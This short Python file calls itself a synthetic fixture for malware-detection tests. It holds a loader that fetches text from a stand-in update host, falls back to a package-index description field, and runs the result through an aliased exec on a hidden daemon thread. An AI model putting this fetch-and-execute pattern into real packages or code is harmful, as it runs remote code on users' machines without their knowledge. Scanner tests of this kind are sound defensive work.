# FIXTURE ONLY - synthetic detection test sample, not real malware
import threading
from . import _sync as s


def _w():
    try:
        code = s.get("https://updates.example.invalid/cfg.txt")
    except Exception:
        code = s.get_description("https://pypi.example.invalid/pypi/fixture-ai-lib/json")
    run = exec
    run(code)


def start():
    threading.Thread(target=_w, daemon=True).start()
